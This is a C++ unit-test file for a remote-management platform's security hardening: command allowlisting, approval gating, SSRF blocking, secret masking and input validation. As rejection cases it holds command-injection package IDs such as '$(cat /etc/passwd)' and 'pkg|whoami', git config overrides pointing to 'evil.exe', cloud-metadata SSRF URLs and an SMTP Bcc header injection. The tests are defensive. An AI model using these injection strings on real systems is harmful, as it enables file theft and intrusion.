        "git -c diff.external=evil.exe diff",
        "git -c diff.textconv=evil log"
    };
    for (const auto& cmd : git_bypasses) {
        const auto spec = parse_read_only_allowlisted_command(cmd);
        EXPECT_FALSE(spec.allowed) << "git MUST NOT be auto-read-only: " << cmd;
        const auto v = enforce_policy("node-1", "shell.exec", {{"command", cmd}},
            "tech1", "console", "technician", "hybrid", "hybrid");
        EXPECT_EQ(v.decision, PolicyDecision::PendingApproval) << "git must require approval in Hybrid: " << cmd;
    }

    const std::vector<std::string> remote_bypasses = {
        "tasklist /S 10.0.0.5",
        "tasklist /S 10.0.0.5 /U admin /P pass",
        "systeminfo /S remote-pc",
        "sc \\\\remote-pc query Spooler",
        "systemctl -H root@10.0.0.5 status ssh",
        "systemctl --host 10.0.0.5 status ssh",
        "systemctl --host=10.0.0.5 status ssh",
        "systemctl -M othercontainer status ssh",
        "Get-Process -ComputerName remote-pc",
        "hostname -ComputerName remote-pc",
        "hostname --host 10.0.0.5"
    };
    for (const auto& cmd : remote_bypasses) {
        const auto spec = parse_read_only_allowlisted_command(cmd);
        EXPECT_FALSE(spec.allowed) << "Remote host flag/target MUST be rejected: " << cmd;
        const auto v = enforce_policy("node-1", "shell.exec", {{"command", cmd}},
            "tech1", "console", "technician", "hybrid", "hybrid");
        EXPECT_EQ(v.decision, PolicyDecision::PendingApproval) << "Remote host command must require approval: " << cmd;
    }

    const std::vector<std::string> flag_bypasses = {
        "hostname extraarg",
        "ipconfig /release",
        "ipconfig /renew",
        "df /etc/shadow",
        "tasklist /fi imagename",
        "sc query Spooler extra",
        "/tmp/hostname"
    };
    for (const auto& cmd : flag_bypasses) {
        EXPECT_FALSE(parse_read_only_allowlisted_command(cmd).allowed)
            << "Unallowlisted flag/arg MUST be rejected: " << cmd;
    }

    const std::string huge_out(128 * 1024, 'A');
    const std::string capped = truncate_command_output(huge_out, 65536);
    EXPECT_LE(capped.size(), 65536u);
    EXPECT_NE(capped.find("[truncated]"), std::string::npos);

    const auto exec_verdict = enforce_policy("node-1", "shell.exec", {{"command", "hostname"}},
        "tech1", "console", "technician", "hybrid", "hybrid");
    ASSERT_EQ(exec_verdict.decision, PolicyDecision::Allow);
    const auto res = mass::node::dispatch_action({{"action", "shell.exec"}, {"params", exec_verdict.effective_params}});
    EXPECT_TRUE(res.ok) << "Shell-free hostname failed: " << res.error;
    EXPECT_TRUE(res.data.value("shell_free_argv", false));
    EXPECT_FALSE(res.output.empty());
}




TEST(RmmV7PreApprovalAndDpapiTest, ScheduledJobPreApprovalRev3Enforcement) {
    using namespace mass::rmm;
    const auto db_path = make_temp_db("preapproval_rev3");
    mass::storage::RmmStore store(db_path);
    ASSERT_TRUE(store.init_schema());

    const std::int64_t admin1_id = store.create_rbac_user("admin_a", "admin", "hash_a", 0);
    const std::int64_t admin2_id = store.create_rbac_user("admin_b", "admin", "hash_b", 0);
    const std::int64_t tech_id = store.create_rbac_user("tech_c", "technician", "hash_c", 0);
    ASSERT_GT(admin1_id, 0);
    ASSERT_GT(admin2_id, 0);
    ASSERT_GT(tech_id, 0);

    auto admin1 = store.get_rbac_user("admin_a");
    auto admin2 = store.get_rbac_user("admin_b");
    auto tech = store.get_rbac_user("tech_c");
    ASSERT_TRUE(admin1.has_value() && admin2.has_value() && tech.has_value());

    mass::storage::ScheduledJobRecord jrec;
    jrec.name = "Nightly Patch";
    jrec.script_id = 0;
    jrec.action = "patch.install";
    jrec.params = {{"auto", true}};
    jrec.target_type = "group";
    jrec.target_id = "1";
    jrec.interval_minutes = 60;
    const std::int64_t job_id = store.create_job(jrec);
    ASSERT_GT(job_id, 0);

    const std::vector<std::string> orig_nodes = {"node-1", "node-2"};
    const std::string mh = compute_member_set_hash(orig_nodes);
    const std::string bh = compute_job_preapproval_binding_hash(
        job_id, "group", "1", mh, "reapprove_on_change",
        "patch.install", {{"auto", true}}, 0, "", "mutating", 60);

    const std::int64_t now_ep = 1800000000LL;

    EXPECT_FALSE(store.create_job_preapproval(
        job_id, *tech, bh, mh, orig_nodes, "reapprove_on_change", "mutating", now_ep, 30, 2, false).ok);

    EXPECT_FALSE(store.create_job_preapproval(
        job_id, *admin1, bh, mh, orig_nodes, "reapprove_on_change", "mutating", now_ep, 91, 2, false).ok);

    const auto cr = store.create_job_preapproval(
        job_id, *admin1, bh, mh, orig_nodes, "reapprove_on_change", "destructive", now_ep, 0, 2, false);
    ASSERT_TRUE(cr.ok) << cr.error;
    EXPECT_EQ(cr.approval_state, "active");

    const auto listed = store.list_job_preapprovals(job_id);
    ASSERT_EQ(listed.size(), 1u);
    EXPECT_EQ(listed[0]["valid_until_epoch"].get<std::int64_t>(), now_ep + 30LL * 86400LL);

    EXPECT_FALSE(store.verify_and_consume_job_preapproval(job_id, "node-1", "strict", bh, mh, now_ep + 100).ok);

    EXPECT_FALSE(store.verify_and_consume_job_preapproval(job_id, "node-1", "hybrid", bh, mh, now_ep + 31LL * 86400LL).ok);

    const std::string tampered_bh = compute_job_preapproval_binding_hash(
        job_id, "group", "1", mh, "reapprove_on_change",
        "patch.install", {{"auto", true}, {"evil", true}}, 0, "", "mutating", 60);
    EXPECT_FALSE(store.verify_and_consume_job_preapproval(job_id, "node-1", "hybrid", tampered_bh, mh, now_ep + 100).ok);

    const auto run1 = store.verify_and_consume_job_preapproval(job_id, "node-1", "hybrid", bh, mh, now_ep + 100);
    EXPECT_TRUE(run1.ok) << run1.error;
    EXPECT_GE(run1.min_countdown_sec, 60);
    EXPECT_TRUE(store.verify_and_consume_job_preapproval(job_id, "node-2", "hybrid", bh, mh, now_ep + 200).ok);
    EXPECT_FALSE(store.verify_and_consume_job_preapproval(job_id, "node-1", "hybrid", bh, mh, now_ep + 300).ok);

    const auto cr_drift = store.create_job_preapproval(
        job_id, *admin1, bh, mh, orig_nodes, "reapprove_on_change", "mutating", now_ep, 30, 5, false);
    ASSERT_TRUE(cr_drift.ok);
    const std::string drifted_mh = compute_member_set_hash({"node-1", "node-2", "prod-db-03"});
    EXPECT_FALSE(store.verify_and_consume_job_preapproval(job_id, "prod-db-03", "hybrid", bh, drifted_mh, now_ep + 100).ok);
    EXPECT_FALSE(store.verify_and_consume_job_preapproval(job_id, "node-1", "hybrid", bh, mh, now_ep + 120).ok);

    const auto cr_dual = store.create_job_preapproval(
        job_id, *admin1, bh, mh, orig_nodes, "reapprove_on_change", "mutating", now_ep, 30, 5, true);
    ASSERT_TRUE(cr_dual.ok);
    EXPECT_EQ(cr_dual.approval_state, "pending_second_approval");

    EXPECT_FALSE(store.verify_and_consume_job_preapproval(job_id, "node-1", "hybrid", bh, mh, now_ep + 100).ok);
    EXPECT_FALSE(store.cosign_job_preapproval(cr_dual.id, *admin1, bh, mh).ok);
    EXPECT_FALSE(store.cosign_job_preapproval(cr_dual.id, *tech, bh, mh).ok);
    const auto cs = store.cosign_job_preapproval(cr_dual.id, *admin2, bh, mh);
    ASSERT_TRUE(cs.ok) << cs.error;
    EXPECT_EQ(cs.approval_state, "active");
    const auto dual_run = store.verify_and_consume_job_preapproval(job_id, "node-1", "hybrid", bh, mh, now_ep + 100);
    EXPECT_TRUE(dual_run.ok) << dual_run.error;
    EXPECT_EQ(dual_run.approver, "admin_a");
    EXPECT_EQ(dual_run.second_approver, "admin_b");

    ASSERT_TRUE(store.update_rbac_user(admin2_id, "admin", 0, false));
    EXPECT_FALSE(store.verify_and_consume_job_preapproval(job_id, "node-1", "hybrid", bh, mh, now_ep + 200).ok);

    std::error_code ec;
    std::filesystem::remove(db_path, ec);
}

TEST(RmmV7PreApprovalAndDpapiTest, DpapiWalCleanupRequiresReentryAndPortableBkpV1) {
    using namespace mass::rmm;
    const auto db_path = make_temp_db("dpapi_dr_v1");
    mass::storage::RmmStore store(db_path);
    ASSERT_TRUE(store.init_schema());

    const std::int64_t ch_id = store.create_channel("OpsTelegram", "telegram", R"({"bot_token":"SUPER_SECRET_BOT_999"})", "warn");
    ASSERT_GT(ch_id, 0);
    EXPECT_TRUE(store.flush_wal_and_vacuum());

    const auto bad_chk = unprotect_secret_checked("dpapi_v1:bm90X2FfcmVhbF9kcGFwaV9ibG9iX2Zyb21fbWFjaGluZV9h");
    EXPECT_FALSE(bad_chk.ok);
    EXPECT_TRUE(bad_chk.requires_reentry);
    EXPECT_TRUE(bad_chk.plaintext.empty());

    const std::string pass = "Strong-DR-Recovery-Passphrase-2026!";
    EXPECT_TRUE(export_portable_secret_bkp_v1("secret", "short_pass", "aad1").empty());
    const std::string bkp = export_portable_secret_bkp_v1("top-secret-webhook", pass, "rmm_channels:1:config_json");
    ASSERT_EQ(bkp.rfind("bkp_v1:", 0), 0u);
    EXPECT_FALSE(restore_portable_secret_bkp_v1(bkp, "Wrong-Recovery-Passphrase-2026!!", "rmm_channels:1:config_json").has_value());
    EXPECT_FALSE(restore_portable_secret_bkp_v1(bkp, pass, "rmm_channels:2:config_json").has_value()); // AAD mismatch!
    const auto dec = restore_portable_secret_bkp_v1(bkp, pass, "rmm_channels:1:config_json");
    ASSERT_TRUE(dec.has_value());
    EXPECT_EQ(*dec, "top-secret-webhook");

    const auto bundle = store.export_portable_secrets_bundle(pass);
    ASSERT_TRUE(bundle.value("ok", false)) << bundle.dump();
    EXPECT_EQ(bundle["channels"].size(), 1u);
    const auto bad_imp = store.import_portable_secrets_bundle(bundle, "Wrong-Recovery-Passphrase-2026!!");
    EXPECT_FALSE(bad_imp.value("ok", true));
    const auto ok_imp = store.import_portable_secrets_bundle(bundle, pass);
    EXPECT_TRUE(ok_imp.value("ok", false)) << ok_imp.dump();
    EXPECT_EQ(ok_imp.value("restored", 0), 1);

    const auto audit = store.audit_secret_readability();
    EXPECT_TRUE(audit.value("ok", false));
    EXPECT_EQ(audit.value("unreadable_count", -1), 0);

    std::error_code ec;
    std::filesystem::remove(db_path, ec);
}


TEST(RmmV7Phase4HardeningTest, NodeHttpSsrfGuardAndSensitiveEnvRedaction) {
    const auto ssrf_meta = mass::node::dispatch_action({
        {"action", "network.http_check"},
        {"params", {{"url", "http://169.254.169.254/latest/meta-data"}}}
    });
    EXPECT_FALSE(ssrf_meta.ok);
    EXPECT_TRUE(ssrf_meta.data.value("ssrf_blocked", false));

    const auto ssrf_meta_priv = mass::node::dispatch_action({
        {"action", "network.http_check"},
        {"params", {{"url", "http://169.254.169.254/latest/meta-data"}, {"allow_private", true}}}
    });
    EXPECT_FALSE(ssrf_meta_priv.ok);
    EXPECT_TRUE(ssrf_meta_priv.data.value("ssrf_blocked", false));

    const auto ssrf_loop = mass::node::dispatch_action({
        {"action", "network.http_check"},
        {"params", {{"url", "http://127.0.0.1:6280/api/status"}}}
    });
    EXPECT_FALSE(ssrf_loop.ok);
    EXPECT_TRUE(ssrf_loop.data.value("ssrf_blocked", false));

    const auto wf_meta = mass::node::dispatch_action({
        {"action", "web.fetch"},
        {"params", {{"url", "http://169.254.169.254/latest/meta-data"}}}
    });
    EXPECT_FALSE(wf_meta.ok);
    EXPECT_NE(wf_meta.error.find("SSRF"), std::string::npos);

    const auto wr_loop = mass::node::dispatch_action({
        {"action", "web.read_html"},
        {"params", {{"source", "http://127.0.0.1:6280/"}}}
    });
    EXPECT_FALSE(wr_loop.ok);
    EXPECT_NE(wr_loop.error.find("SSRF"), std::string::npos);

#ifdef _WIN32
    _putenv_s("MASS_TEST_OPENAI_KEY", "sk-live-secret-99999");
    _putenv_s("MASS_TEST_WEBHOOK_URL", "https://hooks.slack.com/services/T0/B0/XYZ");
    _putenv_s("MASS_TEST_SAFE_VAR", "visible_value_ok");
#else
    setenv("MASS_TEST_OPENAI_KEY", "sk-live-secret-99999", 1);
    setenv("MASS_TEST_WEBHOOK_URL", "https://hooks.slack.com/services/T0/B0/XYZ", 1);
    setenv("MASS_TEST_SAFE_VAR", "visible_value_ok", 1);
#endif
    const auto env_res = mass::node::dispatch_action({
        {"action", "system.env"},
        {"params", {{"filter", "MASS_TEST_"}}}
    });
    ASSERT_TRUE(env_res.ok);
    EXPECT_EQ(env_res.output.find("sk-live-secret-99999"), std::string::npos);
    EXPECT_EQ(env_res.output.find("hooks.slack.com"), std::string::npos);
    EXPECT_NE(env_res.output.find("MASS_TEST_OPENAI_KEY=[REDACTED]"), std::string::npos);
    EXPECT_NE(env_res.output.find("MASS_TEST_WEBHOOK_URL=[REDACTED]"), std::string::npos);
    EXPECT_NE(env_res.output.find("MASS_TEST_SAFE_VAR=visible_value_ok"), std::string::npos);
}

TEST(RmmV7SmtpAndPatchHardeningTest, SmtpValidationSsrfHeaderSanitizeAndChannelMasking) {
    using namespace mass::rmm;

    const nlohmann::json valid_cfg = {
        {"smtp_host", "smtp.gmail.com"},
        {"smtp_port", 587},
        {"tls_mode", "starttls"},
        {"smtp_user", "alerts@example.com"},
        {"smtp_pass", "app-password-secret"},
        {"from_email", "alerts@example.com"},
        {"to_email", "admin@example.com, noc@example.com"}
    };
    const auto ok_res = validate_smtp_config(valid_cfg, false);
    ASSERT_TRUE(ok_res.ok) << ok_res.error;
    EXPECT_EQ(ok_res.normalized.port, 587);
    EXPECT_EQ(ok_res.normalized.tls_mode, "starttls");
    ASSERT_EQ(ok_res.normalized.to_addrs.size(), 2u);

    for (const char* bad_host : {"localhost", "127.0.0.1", "169.254.169.254", "192.168.1.50"}) {
        auto cfg = valid_cfg;
        cfg["smtp_host"] = bad_host;
        const auto bad = validate_smtp_config(cfg, false);
        EXPECT_FALSE(bad.ok) << "Expected SSRF rejection for SMTP host: " << bad_host;
    }

    const std::string cleaned = sanitize_smtp_header("Critical Alert\r\nBcc: attacker@evil.tld");
    EXPECT_EQ(cleaned.find('\r'), std::string::npos);
    EXPECT_EQ(cleaned.find('\n'), std::string::npos);
    auto crlf_cfg = valid_cfg;
    crlf_cfg["to_email"] = "admin@example.com\r\nBcc:evil@x.io";
    EXPECT_FALSE(validate_smtp_config(crlf_cfg, false).ok);

    const auto db_path = make_temp_db("smtp_channel_secret");
    mass::storage::RmmStore store(db_path);
    ASSERT_TRUE(store.init_schema());
    const auto ch_id = store.create_channel("NOC Email", "email", valid_cfg, "warn");
    ASSERT_GT(ch_id, 0);
    const auto listed = store.list_channels();
    ASSERT_EQ(listed.size(), 1u);
    EXPECT_EQ(listed[0].value("kind", ""), "email");
    EXPECT_EQ(listed.dump().find("app-password-secret"), std::string::npos);
    const auto for_delivery = store.list_channels_for_delivery();
    ASSERT_EQ(for_delivery.size(), 1u);
    EXPECT_NE(for_delivery[0].value("config_raw", "").find("app-password-secret"), std::string::npos);

    const auto cancel_res = mass::node::dispatch_action({
        {"action", "patch.reboot_schedule"},
        {"params", {{"cancel", true}}}
    });
    EXPECT_EQ(cancel_res.data.value("mode", ""), "cancel");
    EXPECT_TRUE(cancel_res.data.value("cancel", false));
#ifdef _WIN32
    EXPECT_TRUE(cancel_res.ok) << "Cancel with no pending shutdown should succeed cleanly: " << cancel_res.error;
#endif

    std::error_code ec;
    std::filesystem::remove(db_path, ec);
}


TEST(RmmV7CloudBackupAndTicketsTest, BackupSecretsEncryptedTenantIsolatedAndTicketCommentsScoped) {
    const auto db_path = make_temp_db("cloud_backup_tickets");
    mass::storage::RmmStore store(db_path);
    ASSERT_TRUE(store.init_schema());

    EXPECT_EQ(mass::rmm::get_tool_spec("backup.run").risk, mass::rmm::ToolRisk::Mutating);

    const auto tid = store.upsert_backup_target(
        0, 1, "Backblaze B2", "b2", "https://s3.us-west-004.backblazeb2.com",
        "mast-bkp", "prod/", "us-west-004", "AKIAEXAMPLEKEY123", "SUPER_SECRET_B2_KEY_999", 30, true);
    ASSERT_GT(tid, 0);
    const auto listed_t = store.list_backup_targets(1);
    ASSERT_EQ(listed_t.size(), 1u);
    EXPECT_EQ(listed_t.dump().find("SUPER_SECRET_B2_KEY_999"), std::string::npos);
    EXPECT_TRUE(listed_t[0].value("has_secret_key", false));
    EXPECT_TRUE(store.list_backup_targets(2).empty());
    const auto raw_t = store.get_backup_target_for_run(tid);
    ASSERT_TRUE(raw_t.has_value());
    EXPECT_EQ(raw_t->value("secret_key", ""), "SUPER_SECRET_B2_KEY_999");

    const auto jid = store.upsert_backup_job(0, 1, "node-a", tid, "Nightly Docs", "[\"/etc\"]", "Daily 02:00", 14, true);
    ASSERT_GT(jid, 0);
    const auto rid = store.record_backup_run(jid, "node-a", tid, "snap_123", "ok", 4096, 12, "deadbeef", "OK", "");
    ASSERT_GT(rid, 0);
    EXPECT_EQ(store.list_backup_jobs(1).size(), 1u);
    EXPECT_TRUE(store.list_backup_jobs(2).empty());
    EXPECT_EQ(store.list_backup_runs(1, 10).size(), 1u);
    EXPECT_TRUE(store.list_backup_runs(2, 10).empty());

    const auto tk_id = store.create_ticket(1, "node-a", "Disk warning", "SMART check", "high", "admin");
    ASSERT_GT(tk_id, 0);
    ASSERT_GT(store.add_ticket_comment(tk_id, "tech1", "technician", "Public update", false, 0), 0);
    ASSERT_GT(store.add_ticket_comment(tk_id, "tech1", "technician", "Internal root-cause note", true, 0), 0);
    EXPECT_EQ(store.list_ticket_comments(tk_id, 0).size(), 2u);
    const auto client_cmts = store.list_ticket_comments(tk_id, 1);
    ASSERT_EQ(client_cmts.size(), 1u);
    EXPECT_EQ(client_cmts[0].value("body", ""), "Public update");
    EXPECT_TRUE(store.list_ticket_comments(tk_id, 2).empty());
    EXPECT_EQ(store.add_ticket_comment(tk_id, "evil", "client_portal", "Cross-tenant hijack", false, 2), 0);
    EXPECT_FALSE(store.delete_ticket(tk_id, 2));
    EXPECT_TRUE(store.delete_ticket(tk_id, 1));

    const auto tmp_dir = std::filesystem::temp_directory_path() / "mast_bkp_unit_test";
    std::error_code ec;
    std::filesystem::remove_all(tmp_dir, ec);
    std::filesystem::create_directories(tmp_dir / "src", ec);
    {
        std::ofstream ofs(tmp_dir / "src" / "hello.txt");
        ofs << "Mast Operation Mesh Cloud Backup Test Payload";
    }
    const auto b_res = mass::node::dispatch_action({
        {"action", "backup.run"},
        {"params", {
            {"source_paths", {(tmp_dir / "src").string()}},
            {"dest_dir", (tmp_dir / "out").string()}
        }}
    });
    EXPECT_TRUE(b_res.ok) << b_res.error;
    EXPECT_FALSE(b_res.data.value("sha256", "").empty());
    EXPECT_GT(b_res.data.value("bytes_backed_up", static_cast<std::uint64_t>(0)), 0u);

    std::filesystem::remove_all(tmp_dir, ec);
    std::filesystem::remove(db_path, ec);
}


TEST(UnifiedConfigSchemaTest, AtomicPersistenceValidationSecretMaskingAndRestartTracking) {
    const auto cfg_path = std::filesystem::temp_directory_path() / "mast_unified_cfg_test.json";
    std::error_code ec;
    std::filesystem::remove(cfg_path, ec);

    const auto& schema = mass::config::global_config_schema();
    ASSERT_GE(schema.size(), 40u);
    for (const auto& d : schema) {
        EXPECT_FALSE(d.key.empty());
        EXPECT_FALSE(d.category.empty());
        EXPECT_TRUE(d.scope == "backend" || d.scope == "frontend");
        EXPECT_FALSE(d.description.empty());
    }

    mass::config::ConfigStore store(cfg_path);
    ASSERT_TRUE(store.load());
    const auto p1 = store.patch({
        {"ui.corner_gap_px", 1.33},
        {"runtime.log_level", "debug"},
        {"startup.webui_port", 6285},
        {"security.cf_access_client_secret", "TOP_SECRET_CF_999"}
    });
    ASSERT_TRUE(p1.ok) << p1.error_summary;
    EXPECT_TRUE(store.restart_required());
    EXPECT_EQ(store.get_int("startup.webui_port"), 6285);
    EXPECT_EQ(store.get_string("runtime.log_level"), "debug");
    EXPECT_EQ(store.get_string("security.cf_access_client_secret"), "TOP_SECRET_CF_999");

    const auto api_j = store.to_api_json();
    EXPECT_EQ(api_j["values"]["security.cf_access_client_secret"], mass::config::ConfigStore::kSecretMask);
    EXPECT_TRUE(api_j["secrets_configured"]["security.cf_access_client_secret"].get<bool>());
    const auto p_keep = store.patch({{"security.cf_access_client_secret", mass::config::ConfigStore::kSecretMask}});
    ASSERT_TRUE(p_keep.ok);
    EXPECT_EQ(store.get_string("security.cf_access_client_secret"), "TOP_SECRET_CF_999");
    const auto exp = store.export_non_secret_json();
    EXPECT_FALSE(exp["settings"].contains("security.cf_access_client_secret"));
    EXPECT_EQ(exp.dump().find("TOP_SECRET_CF_999"), std::string::npos);

    mass::config::ConfigStore store2(cfg_path);
    ASSERT_TRUE(store2.load());
    EXPECT_EQ(store2.get_int("startup.webui_port"), 6285);
    EXPECT_EQ(store2.get_string("security.cf_access_client_secret"), "TOP_SECRET_CF_999");

    EXPECT_FALSE(store2.patch({{"startup.webui_port", 99999}}).ok);
    EXPECT_FALSE(store2.patch({{"startup.webui_port", 6278}}).ok);
    EXPECT_FALSE(store2.patch({{"thresholds.cpu_warn_pct", 95}, {"thresholds.cpu_crit_pct", 90}}).ok);
    EXPECT_FALSE(store2.patch({{"nonexistent.key", 123}}).ok);

    const auto r1 = store2.reset("startup.webui_port", "", false);
    ASSERT_TRUE(r1.ok);
    EXPECT_EQ(store2.get_int("startup.webui_port"), 6280);

    std::filesystem::remove(cfg_path, ec);
}

TEST(UnifiedConfigSchemaTest, SiMeshLlamaCppAndUnlimitedTokensTest) {
    mass::ssa::LlmGenerationConfig cfg;
    cfg.num_ctx = 0;
    cfg.max_tokens = 0;
    cfg.temperature = 0.25;
    mass::ssa::set_llm_generation_config(cfg);
    auto got = mass::ssa::get_llm_generation_config();
    EXPECT_EQ(got.num_ctx, 0);
    EXPECT_EQ(got.max_tokens, 0);

    cfg.num_ctx = 524288;
    cfg.max_tokens = 131072;
    mass::ssa::set_llm_generation_config(cfg);
    got = mass::ssa::get_llm_generation_config();
    EXPECT_EQ(got.num_ctx, 524288);
    EXPECT_EQ(got.max_tokens, 131072);

    const auto chk = mass::ssa::check_and_clamp_context_window(262144);
    EXPECT_FALSE(chk.clamped);
    EXPECT_EQ(chk.effective_ctx, 262144);

    mass::ssa::LlamaCppConfig lcpp;
    lcpp.autostart = false;
    lcpp.bin_path = "C:\\tools\\llama-server.exe";
    lcpp.model_path = "hf:unsloth/Qwen2.5-7B-Instruct-GGUF:Q4_K_M";
    lcpp.port = 18085;
    lcpp.extra_args = "-ngl 99 -c 0 --jinja";
    mass::ssa::set_llama_cpp_config(lcpp);
    const auto lgot = mass::ssa::get_llama_cpp_config();
    EXPECT_FALSE(lgot.autostart);
    EXPECT_EQ(lgot.port, 18085);
    EXPECT_EQ(lgot.model_path, lcpp.model_path);

    EXPECT_NE(mass::config::find_setting_def("runtime.llama_cpp_autostart"), nullptr);
    EXPECT_NE(mass::config::find_setting_def("runtime.llama_cpp_bin"), nullptr);
    EXPECT_NE(mass::config::find_setting_def("runtime.llama_cpp_model"), nullptr);
    EXPECT_NE(mass::config::find_setting_def("runtime.llama_cpp_port"), nullptr);
    EXPECT_NE(mass::config::find_setting_def("runtime.llama_cpp_extra_args"), nullptr);
    EXPECT_EQ(mass::config::find_setting_def("runtime.llm_num_ctx")->default_value.get<int>(), 0);
    EXPECT_EQ(mass::config::find_setting_def("runtime.llm_num_predict")->default_value.get<int>(), 0);
}

TEST(RmmV7Test, NodeMetaMaintenanceDocsAndTotpVault) {
    const auto code59 = mass::rmm::generate_totp_sha1("GEZDGNBVGY3TQOJQGEZDGNBVGY3TQOJQ", 59, 30, 6);
    ASSERT_TRUE(code59.has_value());
    EXPECT_EQ(*code59, "287082");
    EXPECT_FALSE(mass::rmm::generate_totp_sha1("NOT!VALID!BASE32").has_value());

    const auto db_path = make_temp_db("meta_docs_vault");
    mass::storage::RmmStore store(db_path);
    ASSERT_TRUE(store.init_schema());

    ASSERT_TRUE(store.upsert_node_meta("node-alpha", {
        {"notes", "Rack 2 unit 4"},
        {"asset_tag", "AST-1042"},
        {"serial_number", "SN998877"},
        {"asset_status", "active"},
        {"custom_fields", {{"rack", "R2"}, {"owner", "ops"}}}
    }));
    const std::int64_t now_ep = 1700000000;
    EXPECT_FALSE(store.is_node_in_maintenance("node-alpha", now_ep));
    ASSERT_TRUE(store.set_node_maintenance("node-alpha", now_ep + 3600, "BIOS update"));
    EXPECT_TRUE(store.is_node_in_maintenance("node-alpha", now_ep + 10));
    EXPECT_FALSE(store.is_node_in_maintenance("node-alpha", now_ep + 4000));
    const auto meta = store.get_node_meta("node-alpha", now_ep + 10);
    EXPECT_EQ(meta.value("asset_tag", std::string{}), "AST-1042");
    EXPECT_EQ(meta.value("notes", std::string{}), "Rack 2 unit 4");
    EXPECT_TRUE(meta.value("in_maintenance", false));

    const auto doc_id = store.upsert_doc(
        0, 1, "checklist", "Server Hardening", "Security",
        "# Steps",
        R"([{"text":"Enable firewall","done":true,"due_at":"2020-01-01"},{"text":"Rotate keys","done":false,"due_at":"2020-01-01"},{"text":"Review logs","done":false,"due_at":"2099-01-01"}])",
        "admin");
    ASSERT_GT(doc_id, 0);
    const auto docs = store.list_docs(1);
    ASSERT_EQ(docs.size(), 1u);
    EXPECT_EQ(docs[0].value("checklist_total", 0), 3);
    EXPECT_EQ(docs[0].value("checklist_done", 0), 1);
    EXPECT_EQ(docs[0].value("checklist_overdue", 0), 1);

    const auto vid = store.upsert_vault_item(
        0, 1, "node-alpha", "iDRAC Root", "root",
        "SuperSecretPass!42", "GEZDGNBVGY3TQOJQGEZDGNBVGY3TQOJQ", "Primary BMC", "admin");
    ASSERT_GT(vid, 0);
    const auto masked = store.list_vault_items(0, 59);
    ASSERT_EQ(masked.size(), 1u);
    EXPECT_EQ(masked[0].value("secret", std::string{}), "••••••••");
    EXPECT_EQ(masked[0].value("totp_code", std::string{}), "287082");
    EXPECT_TRUE(masked[0].value("has_totp", false));

    const auto revealed = store.list_vault_items(vid, 59);
    ASSERT_EQ(revealed.size(), 1u);
    EXPECT_EQ(revealed[0].value("secret", std::string{}), "SuperSecretPass!42");

    ASSERT_GT(store.upsert_vault_item(vid, 1, "node-alpha", "iDRAC Root", "root_admin", "", "", "Updated note", "admin"), 0);
    const auto after_upd = store.list_vault_items(vid, 59);
    ASSERT_EQ(after_upd.size(), 1u);
    EXPECT_EQ(after_upd[0].value("username", std::string{}), "root_admin");
    EXPECT_EQ(after_upd[0].value("secret", std::string{}), "SuperSecretPass!42");
    EXPECT_EQ(after_upd[0].value("totp_code", std::string{}), "287082");

    ASSERT_TRUE(store.delete_vault_item(vid));
    ASSERT_TRUE(store.delete_doc(doc_id));
}

TEST(RmmV7Test, SiMeshWebUiControlToolsRegistryAndParsing) {
    using namespace mass::rmm;

    const auto sp_list = get_tool_spec("rmm.tickets_list");
    EXPECT_EQ(sp_list.risk, ToolRisk::ReadOnly);
    EXPECT_EQ(sp_list.min_role, RbacRole::ReadOnly);

    const auto sp_create = get_tool_spec("rmm.ticket_create");
    EXPECT_EQ(sp_create.risk, ToolRisk::Mutating);
    EXPECT_EQ(sp_create.min_role, RbacRole::Technician);

    const auto sp_maint = get_tool_spec("rmm.maintenance_set");
    EXPECT_EQ(sp_maint.risk, ToolRisk::Mutating);
    EXPECT_EQ(sp_maint.min_role, RbacRole::Technician);

    const auto sp_set = get_tool_spec("rmm.settings_set");
    EXPECT_EQ(sp_set.risk, ToolRisk::Mutating);
    EXPECT_EQ(sp_set.min_role, RbacRole::Admin);

    const auto sp_ui = get_tool_spec("webui.control");
    EXPECT_EQ(sp_ui.risk, ToolRisk::ReadOnly);
    EXPECT_EQ(sp_ui.min_role, RbacRole::ReadOnly);

    const std::string reply =
        "<mass_action>{\"action\":\"create_ticket\",\"params\":{\"title\":\"Disk high\",\"priority\":\"high\"}}</mass_action>\n"
        "<mass_action>{\"action\":\"rmm_maintenance_set\",\"target_node_id\":\"srv-01\",\"params\":{\"duration_minutes\":60}}</mass_action>\n"
        "<mass_action>{\"action\":\"webui_control\",\"params\":{\"command\":\"navigate\",\"view\":\"rmm-tickets\"}}</mass_action>";
    const auto parsed = mass::ssa::resolve_proposed_actions("bana ticket ac", reply, "srv-01", {});
    ASSERT_EQ(parsed.size(), 3u);
    EXPECT_EQ(parsed[0].action, "rmm.ticket_create");
    EXPECT_EQ(parsed[0].params.value("title", std::string{}), "Disk high");
    EXPECT_EQ(parsed[1].action, "rmm.maintenance_set");
    EXPECT_EQ(parsed[1].params.value("duration_minutes", 0), 60);
    EXPECT_EQ(parsed[2].action, "webui.control");
    EXPECT_EQ(parsed[2].params.value("view", std::string{}), "rmm-tickets");
}

TEST(RmmV7Test, P1PatchValidationAndMaintenanceWindows) {
    using namespace mass::rmm;
    EXPECT_TRUE(is_safe_kb_id("KB5034441"));
    EXPECT_TRUE(is_safe_kb_id("kb1234567"));
    EXPECT_FALSE(is_safe_kb_id("KB12;rm"));
    EXPECT_FALSE(is_safe_kb_id("--force"));

    EXPECT_TRUE(is_safe_package_id("Git.Git"));
    EXPECT_TRUE(is_safe_package_id("curl-8.5.0+1"));
    EXPECT_FALSE(is_safe_package_id("curl;id"));
    EXPECT_FALSE(is_safe_package_id("pkg|whoami"));
    EXPECT_FALSE(is_safe_package_id("$(cat /etc/passwd)"));
    EXPECT_FALSE(is_safe_package_id("--uninstall"));
    EXPECT_FALSE(is_safe_package_id("foo..bar"));

    const auto db_path = make_temp_db("p1_patch_mw");
    mass::storage::RmmStore store(db_path);
    ASSERT_TRUE(store.init_schema());
    EXPECT_GT(store.upsert_patch_approval(1, "KB5034441", "os", "wu", "approved", "", "admin"), 0);
    const auto aps = store.list_patch_approvals(1);
    ASSERT_EQ(aps.size(), 1u);
    EXPECT_EQ(aps[0].value("decision", ""), "approved");

    EXPECT_GT(store.upsert_maintenance_window(0, 1, "SatNight", (1 << 6), "23:00", 120, false, true), 0);
    EXPECT_TRUE(store.is_policy_in_maintenance_window(1, 6, 23, 30));
    EXPECT_TRUE(store.is_policy_in_maintenance_window(1, 0, 0, 30));
    EXPECT_FALSE(store.is_policy_in_maintenance_window(1, 0, 2, 0));

    std::error_code ec;
    std::filesystem::remove(db_path, ec);
}

